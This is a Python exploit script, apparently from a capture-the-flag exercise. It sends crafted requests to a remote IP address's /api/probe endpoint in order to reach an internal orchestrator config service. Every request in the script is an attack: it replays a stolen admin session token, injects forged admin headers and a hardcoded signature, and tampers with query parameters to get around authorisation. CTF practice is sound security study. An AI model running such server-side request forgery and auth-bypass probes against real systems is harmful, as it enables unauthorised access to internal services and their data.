import sys,time,json,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import token
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
OP=token("operator")
def call(body, cookie):
    req=urllib.request.Request(B+"/api/probe", data=json.dumps(body).encode(),
        headers={"Content-Type":"application/json","Cookie":"ct_session="+cookie})
    try:
        with urllib.request.urlopen(req, timeout=15) as r: return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code, e.read().decode(errors="replace")
    except Exception as e: return -1, str(e)[:200]
url="http://orchestrator:9000/config"
tests=[
 ("admin-cookie", {"url":url}, ADMIN),
 ("op-headers-cookie", {"url":url,"headers":{"Cookie":"ct_session="+ADMIN}}, OP),
 ("op-headers-auth", {"url":url,"headers":{"Authorization":"Bearer "+ADMIN}}, OP),
 ("op-headers-admsig", {"url":url,"headers":{"X-Admin-Sig":"314cb24d84871363865af6232a1ef3c41220095905ccad256e38b36140102989"}}, OP),
 ("op-headers-admin", {"url":url,"headers":{"X-Admin":"1","X-Role":"admin","X-Forwarded-User":"admin"}}, OP),
 ("op-header-singular", {"url":url,"header":{"Cookie":"ct_session="+ADMIN}}, OP),
 ("op-params-admsig", {"url":url+"?adm_sig=314cb24d84871363865af6232a1ef3c41220095905ccad256e38b36140102989"}, OP),
 ("op-params-token", {"url":url+"?token="+ADMIN}, OP),
 ("op-params-admin", {"url":url+"?admin=1"}, OP),
 ("op-method-post", {"url":url,"method":"POST","body":"{}"}, OP),
 ("op-auth-field", {"url":url,"auth":["admin","admin"]}, OP),
]
for name,body,cookie in tests:
    st,b=call(body,cookie)
    print(f"{name:22} -> {st} {b[:300]!r}", flush=True)
    time.sleep(0.5)
